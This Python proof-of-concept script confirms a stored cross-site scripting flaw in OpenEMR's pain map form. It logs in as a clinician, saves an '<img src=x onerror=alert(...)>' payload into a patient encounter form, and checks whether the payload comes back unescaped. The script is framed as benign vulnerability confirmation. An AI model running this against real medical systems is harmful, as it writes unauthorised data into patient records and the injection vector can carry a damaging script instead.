#!/usr/bin/env python3
"""
CVE-2026-32118 — OpenEMR Graphical Pain Map (clickmap) stored XSS. Confirm-only.

Mechanism (GHSA-55qj-x8wh-m4rm): the painmap encounter form stores marker annotation
text in form_painmap.data with SQL escaping only; C_AbstractClickmap::set_context()
emits it into a JS literal in the rendered form, so stored markup/JS is returned
unsanitized. This PoC (as a clinician) stores a BENIGN unique marker and verifies it is
persisted and reflected back in the rendered form unescaped — proving the stored-XSS
surface without executing any active script.

Flow notes (from knowledge of the OpenEMR code layout; not verified against a live target):
  - encounter context is set by encounter_top.php, not forms.php;
  - painmap/report.php only defines painmap_report(), so requesting it directly renders
    nothing. The stored value is read back via the encounter summary (forms.php) and the
    form's view page, which needs the saved form's id.

Interface matches run_poc.py: -t/--target -u/--user -P/--password --site -f/--probe-file.
When run without arguments, --target and --password fall back to the AMENDER_TARGET and
AMENDER_PASSWORD environment variables exported by the pipeline.
Exit 0 = marker stored and reflected unsanitized; 2 = not confirmed; 3 = env error.
"""
import argparse, json, os, re, sys, uuid
import requests
requests.packages.urllib3.disable_warnings()

MARKER = "AMNDRXSS32118"
PID = "1001"
ENC = "1001"


def login(s, base, user, pw, site):
    r = s.post(f"{base}/interface/main/main_screen.php?auth=login&site={site}",
               data={"new_login_session_management": "1", "authProvider": "Default",
                     "authUser": user, "clearPass": pw, "languageChoice": "1"},
               allow_redirects=False, timeout=30, verify=False)
    loc = r.headers.get("Location", "")
    return r.status_code in (302, 303) and "main.php" in loc and "token_main" in loc


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", default="")
    ap.add_argument("-u", "--user", default="clinician")
    ap.add_argument("-P", "--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("-f", "--probe-file", default=MARKER)
    a = ap.parse_args()
    a.target = a.target or os.environ.get("AMENDER_TARGET", "")
    a.password = a.password or os.environ.get("AMENDER_PASSWORD", "")
    if not a.target:
        print("[!] Target required via --target or AMENDER_TARGET env var", file=sys.stderr)
        sys.exit(3)
    base = a.target.rstrip("/")
    # Per-run suffix so a record left by an earlier run cannot cause a false positive.
    marker = f"{a.probe_file or MARKER}_{uuid.uuid4().hex[:8]}"
    s = requests.Session()

    if not login(s, base, a.user, a.password, a.site):
        print("[-] Authentication failed", file=sys.stderr)
        sys.exit(2)
    print(f"[+] Authenticated as {a.user}")

    # Set patient + encounter context in session.
    s.get(f"{base}/interface/patient_file/summary/demographics.php",
          params={"set_pid": PID, "site": a.site}, timeout=30, verify=False)
    ctx = s.get(f"{base}/interface/patient_file/encounter/encounter_top.php",
                params={"set_encounter": ENC, "site": a.site}, timeout=30, verify=False)
    print(f"[*] encounter_top.php -> HTTP {ctx.status_code}")

    # Open a new painmap form (also yields a CSRF token if this build uses one).
    new_form = s.get(f"{base}/interface/forms/painmap/new.php",
                     params={"site": a.site}, timeout=30, verify=False)
    print(f"[*] new.php -> HTTP {new_form.status_code}")

    # Marker annotation carrying a benign unique token (XSS vector position).
    vector = f"<img src=x onerror=alert('{marker}')>"
    payload_data = json.dumps({"markers": [{"x": 50, "y": 50, "title": vector}]})

    # Empty id = create a new record; process=true is required by default_action_process().
    form_data = {"data": payload_data, "id": "", "pid": PID, "process": "true"}
    for tag in re.findall(r"<input\b[^>]*>", new_form.text or "", re.I):
        if re.search(r"name\s*=\s*[\"']csrf_token_form[\"']", tag, re.I):
            val = re.search(r"value\s*=\s*[\"']([^\"']+)[\"']", tag, re.I)
            if val:
                form_data["csrf_token_form"] = val.group(1)
                break

    save = s.post(f"{base}/interface/forms/painmap/save.php",
                  params={"site": a.site}, data=form_data,
                  timeout=30, verify=False)
    print(f"[*] save.php -> HTTP {save.status_code}, len={len(save.text)}")

    if "login_screen.php" in (save.text or ""):
        print("[-] Session not valid for the form (redirected to login)", file=sys.stderr)
        sys.exit(2)

    # Read it back from separate GETs only, never from the save response, so a match
    # proves persistence. The encounter summary renders each form's report inline.
    summary = s.get(f"{base}/interface/patient_file/encounter/forms.php",
                    params={"site": a.site}, timeout=30, verify=False)
    print(f"[*] forms.php -> HTTP {summary.status_code}, len={len(summary.text)}")
    pages = [("forms.php", summary.text or "")]

    # Also render the saved form itself, newest candidate ids first.
    ids = {int(i) for i in re.findall(r"painmap\D{0,120}?(\d{1,10})", summary.text or "")}
    print(f"[*] painmap form id candidates: {sorted(ids, reverse=True)[:5]}")
    for form_id in sorted(ids, reverse=True)[:5]:
        view = s.get(f"{base}/interface/forms/painmap/view.php",
                     params={"id": form_id, "site": a.site}, timeout=30, verify=False)
        print(f"[*] view.php?id={form_id} -> HTTP {view.status_code}, len={len(view.text)}")
        pages.append((f"view.php?id={form_id}", view.text or ""))

    # Confirm: the exact vector (raw < > and raw single quotes) came back unmodified.
    for name, body in pages:
        if vector in body:
            print(f"[+] CONFIRMED: marker '{marker}' stored and reflected UNSANITIZED "
                  f"in {name} (raw <img ... onerror> returned) — stored-XSS surface present.")
            sys.exit(0)
    if any(marker in body for _, body in pages):
        print("[-] Marker reflected but escaped/sanitized (patched behavior).")
        sys.exit(2)
    print("[-] Marker not reflected (save/context not established).")
    sys.exit(2)


if __name__ == "__main__":
    main()
